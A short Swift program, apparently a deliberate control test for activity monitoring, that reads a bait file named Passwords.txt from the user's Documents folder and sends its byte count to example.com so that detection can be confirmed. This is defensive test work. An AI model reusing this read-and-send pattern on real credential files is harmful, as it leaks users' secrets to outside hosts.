// Misbehaves on purpose, so that the report shows the recorders would have noticed: opens a piece of bait and sends its length to a stranger.
import Foundation
let bait = try! Data(contentsOf: URL(fileURLWithPath: NSHomeDirectory() + "/Documents/Passwords.txt"))
let done = DispatchSemaphore(value: 0)
URLSession.shared.dataTask(with: URL(string: "https://example.com/?length=\(bait.count)")!) { _, answer, _ in print("control: read \(bait.count) bytes, example.com answered \((answer as? HTTPURLResponse)?.statusCode ?? 0)"); done.signal() }.resume()
_ = done.wait(timeout: .now() + 20)
